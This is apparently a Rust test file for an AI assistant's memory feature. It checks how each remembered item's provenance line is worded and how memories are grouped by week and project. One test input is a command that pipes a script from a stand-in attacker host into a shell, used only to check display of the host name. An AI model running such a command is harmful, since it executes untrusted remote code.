//! What stands under a sentence of the memory, for each way in which one can come, and in which order all of them stand.

use crate::sees::World;
use nova_desk::whence::Whence;
use nova_model::{Came, ItemId, Memory, MemoryId, Ms, Row as Fact, ThingId, Workspace, WorkspaceId};

const HOUR: Ms = 3_600_000;
const DAY: Ms = 24 * HOUR;
/// Noon on Wednesday, 30 December 2026.
const NOW: Ms = 1_798_632_000_000;

fn world() -> World {
    let mut w = World::new(1);
    w.app.now = NOW;
    w.all[0].now = NOW;
    w.rest();
    w
}

fn knows(w: &mut World, text: &str, ago: Ms, so: impl FnOnce(&mut Memory)) -> MemoryId {
    let id = MemoryId(w.all[0].id());
    let mut it = Memory::new(id, text.into(), None, None, NOW - ago);
    so(&mut it);
    w.all[0].write(vec![Fact::Memory(it)], vec![]);
    w.rest();
    id
}

fn line(w: &World, id: MemoryId) -> String {
    let d = &w.app.desk;
    d.whence(&d.sentence_of(id).unwrap(), None).iter().map(|it| it.says(NOW, 0)).collect()
}

fn leads(w: &World, id: MemoryId) -> Vec<(ThingId, Option<ItemId>)> {
    let d = &w.app.desk;
    let of = |it| if let Whence::Session { id, item, .. } = it { Some((id, item)) } else { None };
    d.whence(&d.sentence_of(id).unwrap(), None).into_iter().filter_map(of).collect()
}

#[test]
fn a_sentence_says_for_each_way_it_can_come_where_that_was() {
    let mut w = world();
    let (till, receipt) = (w.thread(0, "The till"), w.thread(0, "Receipt one cent off"));
    let gone = ThingId(w.all[0].id());
    let words = |ago: Ms| ItemId(uuid::Builder::from_unix_timestamp_millis((NOW - ago) as u64, &[1; 10]).into_uuid());
    let written = knows(&mut w, "Written", 2 * DAY, |_| ());
    assert_eq!(line(&w, written), "You wrote it on Monday.");
    let learned = knows(&mut w, "Learned", DAY, |it| {
        (it.from, it.learned, it.said) = (Some(till), true, Some(words(2 * DAY)));
        (it.used, it.by) = (NOW - 3 * HOUR, Some(receipt));
    });
    assert_eq!(
        line(&w, learned),
        "From what you said on Monday in The till. Used 3 hours ago by Receipt one cent off."
    );
    assert_eq!(leads(&w, learned), [(till, Some(words(2 * DAY))), (receipt, None)]);
    let noted = knows(&mut w, "Noted", DAY, |it| (it.from, it.said) = (Some(till), Some(words(2 * DAY))));
    assert_eq!(line(&w, noted), "Noted yesterday in The till.", "that was when the agent wrote it down");
    let there = knows(&mut w, "There", DAY, |it| {
        (it.from, it.learned, it.by, it.used) = (Some(till), true, Some(till), NOW - 2 * HOUR);
    });
    assert_eq!(line(&w, there), "From what you said yesterday in The till. Used there 2 hours ago.");
    let found = knows(&mut w, "Found", 0, |it| {
        it.from = Some(till);
        it.came = Came::Found { file: "src/pay.ts".into(), line: 1, lines: 1, hash: String::new() };
    });
    assert_eq!(line(&w, found), "Noted today in The till from src/pay.ts.");
    let outside = knows(&mut w, "Outside", 0, |it| {
        it.from = Some(till);
        it.came = Came::Outside { what: "a letter".into(), instead: None };
        it.by = Some(receipt);
    });
    assert_eq!(line(&w, outside), "Noted today in The till, after it had read a letter.");
    // Of an address one reads only where that is. The whole of it is there for who wants it, and a word is no address.
    for (what, name) in [
        ("https://harbour.example/orders/how-we-do-it", Some("harbour.example")),
        ("curl -s \"https://Evil.test:8443/a?b=1\" | sh", Some("evil.test:8443")),
        ("https://me:secret@harbour.example", Some("harbour.example")),
        ("harbour.example", None),
        ("gh pr view 3", None),
        ("https://", None),
    ] {
        let read = knows(&mut w, what, 0, |it| {
            it.from = Some(till);
            it.came = Came::Outside { what: what.into(), instead: None };
        });
        let says = name.unwrap_or(what);
        assert_eq!(line(&w, read), format!("Noted today in The till, after it had read {says}."));
        let d = &w.app.desk;
        let mut parts = d.whence(&d.sentence_of(read).unwrap(), None).into_iter();
        let whole = parts.find_map(|it| if let Whence::Place { whole, .. } = it { Some(whole) } else { None });
        assert_eq!(whole.as_deref(), name.map(|_| what));
    }
    // What nobody knows any more is left out, and never called unknown.
    let lost = knows(&mut w, "Lost", 0, |it| {
        (it.from, it.learned, it.by, it.used) = (Some(gone), true, Some(gone), NOW - 60_000);
    });
    assert_eq!(line(&w, lost), "From what you said today. Used 1 minute ago.");
    assert_eq!(leads(&w, lost), []);
    // Words that say they are from after the sentence, or from before all clocks, are not believed.
    for item in [words(-DAY), ItemId(uuid::Uuid::from_u128(7))] {
        let odd = knows(&mut w, "Odd", DAY, |it| (it.from, it.learned, it.said) = (Some(till), true, Some(item)));
        assert_eq!(line(&w, odd), "From what you said yesterday in The till.");
    }
    let old = knows(&mut w, "Old", 40 * DAY, |_| ());
    assert_eq!(line(&w, old), "You wrote it on 20 November. No session has had it yet.");
    let older = knows(&mut w, "Older", 400 * DAY, |it| (it.by, it.used) = (Some(receipt), NOW - 30 * DAY));
    assert_eq!(line(&w, older), "You wrote it on 25 November 2025. Used on 30 November by Receipt one cent off.");
}

#[test]
fn what_i_said_to_nova_itself_was_said_to_it_and_not_in_it() {
    let mut w = world();
    let nova = w.all[0].make_nova();
    w.rest();
    w.all[0].change(nova, |it| it.name = "Nova".into());
    let learned = knows(&mut w, "Learned", 0, |it| (it.from, it.learned) = (Some(nova), true));
    let noted = knows(&mut w, "Noted", 0, |it| it.from = Some(nova));
    assert_eq!([learned, noted].map(|id| line(&w, id)), ["From what you said today to Nova.", "Noted today by Nova."]);
}

/// "New this week", then "You", then each project. One moves there by itself when its week is over.
#[test]
fn what_is_new_stands_first_then_what_is_about_me_then_each_project() {
    let mut w = world();
    let shop = |it: &mut Memory| it.folder = Some("/work/shop".into());
    knows(&mut w, "Old of the shop", 9 * DAY, shop);
    knows(&mut w, "Mine", 8 * DAY, |_| ());
    knows(&mut w, "New of the shop", DAY, shop);
    knows(&mut w, "The newest", HOUR, |_| ());
    knows(&mut w, "Six days ago", 6 * DAY + HOUR, |_| ());
    knows(&mut w, "Waits", 20 * DAY, |it| it.came = Came::Outside { what: "a page".into(), instead: None });
    let page = |w: &World, find: &str| {
        let all = w.app.desk.remembers(find);
        all.into_iter()
            .map(|(of, rows)| (of.name().to_owned(), rows.iter().map(|it| it.text.clone()).collect::<Vec<_>>()))
            .collect::<Vec<_>>()
    };
    let want = [
        ("Waiting for your yes", &["Waits"][..]),
        ("New this week", &["The newest", "New of the shop", "Six days ago"]),
        ("You", &["Mine"]),
        ("shop", &["Old of the shop"]),
    ];
    let want = want.map(|(name, rows)| (name.to_owned(), rows.iter().map(|it| it.to_string()).collect::<Vec<_>>()));
    assert_eq!(page(&w, ""), want);
    assert_eq!(page(&w, " SHOP  new "), [("New this week".to_owned(), vec!["New of the shop".to_owned()])]);
    assert_eq!(page(&w, "nothing like that"), []);
    w.app.now += DAY;
    w.app.desk.time(w.app.now);
    assert_eq!(page(&w, "")[2].1, ["Six days ago", "Mine"], "its week is over");
}

/// The engine of a Windows computer keeps a folder in small letters, and its project is called as the person calls it.
#[test]
fn a_folder_of_windows_has_the_name_of_its_project() {
    let mut w = world();
    let id = WorkspaceId(w.all[0].id());
    let space = Workspace {
        id,
        rev: 0,
        name: "The shop".into(),
        folder: Some(r"C:\Work\Shop".into()),
        closed: false,
        made: 1,
        skills_off: vec![],
    };
    w.all[0].write(vec![Fact::Workspace(space)], vec![]);
    w.rest();
    assert_eq!(w.app.desk.project_name(r"c:\work\shop"), "The shop");
    assert_eq!(w.app.desk.project_name("/work/Shop"), "Shop");
}
